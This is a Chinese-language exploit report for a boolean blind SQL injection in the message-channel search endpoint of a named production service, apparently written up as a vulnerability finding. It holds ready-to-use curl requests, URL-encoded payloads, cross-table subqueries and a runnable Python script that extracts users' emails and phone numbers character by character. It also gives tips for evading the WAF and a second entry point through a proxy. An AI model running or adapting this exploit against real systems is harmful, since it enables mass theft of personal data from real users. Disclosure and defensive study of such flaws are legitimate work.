# Hank apollo.gethank.com /users/message-channels/search —— query 参数 SQL 注入（布尔盲注读全库 users.email/phone）

> 归类：sqli · 严重度：critical · 性质：生产库任意只读 SQL（普通用户 Bearer 即可）
> 影响字段：users 表的 email、phone 及同库其它表（可跨表子查询）

## 1. 漏洞成因

消息频道搜索接口把请求参数直接拼进 SQL 的 LIKE 字符串字面量，形如：

```sql
... WHERE <col> LIKE '%<query>%' ...
```

因此用 `%'` 闭合 LIKE 的引号、再补一个 `'%'='` 收尾，即可在字符串外注入布尔表达式：

```
query = %' AND <cond> AND '%'=' 
```

服务端返回 `{"data":[...]}`，命中与否直接体现在 data 是否为空。

## 2. 前置条件

1. HTTPS 可达 `apollo.gethank.com`（或代理入口 `app.gethank.com`）。
2. 一个**任意普通用户**的 Auth0 Bearer（aud = 目标 API，admin=false 即可）。无需管理员、无需 Cookie。
3. 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`；python 用 `trust_env=False` 直连。

## 3. 定标（三发，缺一不可）

```bash
T='<普通用户 access_token>'
H='https://apollo.gethank.com'
P='/users/message-channels/search'

# 3.1 真分支
curl -sS --noproxy '*' -H "Authorization: Bearer $T" -H 'User-Agent: Mozilla/5.0' \
  "$H$P?query=%25%27%20AND%201%3D1%20AND%20%27%25%27%3D%27" -w '\n%{http_code} %{size_download}\n'
# 期望: 200，{"data":[{...}]}，非空

# 3.2 假分支
curl -sS --noproxy '*' -H "Authorization: Bearer $T" -H 'User-Agent: Mozilla/5.0' \
  "$H$P?query=%25%27%20AND%201%3D2%20AND%20%27%25%27%3D%27" -w '\n%{http_code} %{size_download}\n'
# 期望: 200，{"data":[]}

# 3.3 错误 oracle（可选，快速判定注入是否到达 DB）
curl -sS --noproxy '*' -H "Authorization: Bearer $T" \
  "$H$P?query=zz%25%27%20AND%201%2F0%3D1%20AND%20%27%25%27%3D%27" -w '\n%{http_code}\n'
# 期望: 500，{"errors":["Internal server error"]}

# 3.4 阴性对照（无 Bearer）
curl -sS --noproxy '*' "$H$P?query=a" -w '\n%{http_code}\n'
# 期望: 401，{"errors":["Missing or invalid JWT"],"code":null}
```

**判据**：仅 `1=1` 与 `1=2` 之差导致响应体显著不同（本例 2711B / 1 条 vs 11B / 0 条），即证明该表达式被数据库真实求值，而不是被当作字符串或参数化。
（不要硬编码字节数，以两发对照的相对差异为准。）

## 4. 跨表读取

同一通道可直接跑子查询，先做真值校验再盲注：

```bash
# 4.1 线上 users 表行数（二分/直接猜）
query=%' AND (SELECT count(*) FROM users)=52557 AND '%'='      # 真
query=%' AND (SELECT count(*) FROM users)=52558 AND '%'='      # 假

# 4.2 任意用户 email 的真值校验
query=%' AND (SELECT email FROM users WHERE id='<USER_UUID>')='<KNOWN_EMAIL>' AND '%'='   # 真
query=%' AND (SELECT email FROM users WHERE id='<USER_UUID>')='wrong@example.com' AND '%'=' # 假

# 4.3 phone 同理
query=%' AND (SELECT phone FROM users WHERE id='<USER_UUID>')='<KNOWN_PHONE>' AND '%'='   # 真
```

> 若不知道 email/phone 原文，直接走第 5 节的 ascii+substr 逐字符提取，无需先猜整值。

## 5. 逐字符布尔盲注提取（可直接运行）

```python
#!/usr/bin/env python3
# 只读利用：不改库、不堆叠语句。用法：
#   BASE=https://apollo.gethank.com TOKEN=<普通用户 access_token> python3 sqli_blind.py <USER_UUID>
import os
import sys
import time

import requests

BASE = os.environ.get("BASE", "https://apollo.gethank.com")
TOKEN = os.environ["TOKEN"]              # 任意普通用户 Auth0 access_token
PATH = "/users/message-channels/search"

s = requests.Session()
s.trust_env = False                      # 本机有 TUN/全局代理时必须
HEADERS = {
    "Authorization": f"Bearer {TOKEN}",
    "User-Agent": "Mozilla/5.0",
    "Accept": "application/json",
}


def q(cond: str, timeout: int = 30) -> bool:
    """执行一次布尔判定。cond 例: "(SELECT count(*) FROM users)=52557" """
    payload = "%' AND " + cond + " AND '%'='"
    r = s.get(BASE + PATH, params={"query": payload}, headers=HEADERS, timeout=timeout)
    if r.status_code in (401,):
        raise RuntimeError("401: token 无效/过期或 aud 不对 -> " + r.text[:200])
    if r.status_code >= 500:
        raise RuntimeError(f"{r.status_code}: " + r.text[:200])
    r.raise_for_status()
    data = (r.json() or {}).get("data")
    return bool(data)                    # data 非空 == 表达式为真


def dump(expr: str, maxlen: int = 128, sleep: float = 0.3) -> str:
    """对 (expr) 逐字符二值搜索 ASCII 32..126。expr 必须是返回单值的标量子查询。"""
    out = ""
    for i in range(1, maxlen + 1):
        # 越界/为空即结束（substr 越界返回空串，ascii 判定为假）
        if not q(f"ascii(substr(({expr}),{i},1))>0"):
            break
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if q(f"ascii(substr(({expr}),{i},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
        time.sleep(sleep)                # 控速，避免触发边缘 WAF
    return out


if __name__ == "__main__":
    # 0) 自检：真必须真、假必须假，否则立刻停手
    assert q("1=1") is True, "1=1 未返回真，注入点已变化/被参数化"
    assert q("1=2") is False, "1=2 未返回假，判据不成立"

    uid = sys.argv[1] if len(sys.argv) > 1 else "<USER_UUID>"
    print("rows =", "hit" if q("(SELECT count(*) FROM users)>0") else "miss")
    print("email =", dump(f"SELECT email FROM users WHERE id='{uid}'"))
    print("phone =", dump(f"SELECT phone FROM users WHERE id='{uid}'"))
```

判据：`dump()` 返回的字符串以 `@` 域名结尾 / 手机号符合号码形态，且与第 4 节真值校验一致。
（本例对 dump 之外的 2026-01 新注册用户完整提取出 25 字符邮箱，与已有 PII 产物零交集，证明可批量提取。）

## 6. 第二入口（Vercel 代理）

注入在代理入口同路径同样成立，apollo 直连被边缘规则拦时换这条路：

```
GET /api/proxy/users/message-channels/search?query=%25%27%20AND%201%3D1%20AND%20%27%25%27%3D%27 HTTP/1.1
Host: app.gethank.com
Authorization: Bearer <普通用户 access_token>
```

期望与直连一致（真 2711B / 假 11B），说明后端同一实例、同一拼接缺陷。

## 7. 失败原因对照

| 现象 | 原因与处理 |
|---|---|
| 401 `Missing or invalid JWT` | 没带 Bearer / token 过期 / aud 不匹配 → 重新取普通账号 token |
| 1=1 与 1=2 响应完全相同 | 目标已参数化或被网关归一化 → 本条不适用，别继续 |
| 400 / 422 | 编码错误：`%`→`%25`、`'`→`%27`、空格→`%20`、`=`→`%3D`；curl 手拼必须全编码 |
| 502（`union select`、`pg_sleep` 等出现时） | 边缘 WAF 拦截该关键字 → 改用纯布尔子查询 + ascii/substr，别打 union/时间盲 |
| 真分支 data 为空 | 基线 LIKE 本身没命中 → 用 1=1/1=2 两发对照重新校准，不要用固定字节数判断 |
| 提取中途 500/超时 | 频率过高 → 单线程 + ≥0.3s 间隔，失败重试一次再放弃 |

## 8. 影响与边界

- 任意普通登录用户（admin=false）即可跨表读取同库数据，**无需管理员权限**。
- 可枚举 52,557 条量级用户记录的 email / phone，属生产库只读外泄。
- 本条**未做写操作、未堆叠语句**；`union select` / `pg_sleep` 被边缘 WAF 拦（502），可用通道仅布尔子查询。
- 未直接取 `version()`：DB 方言未在本次验证中直接确认（`1/0` 直接 500、`pg_sleep` 作为函数名存在，倾向 PostgreSQL，但勿在报告中当作已证事实）。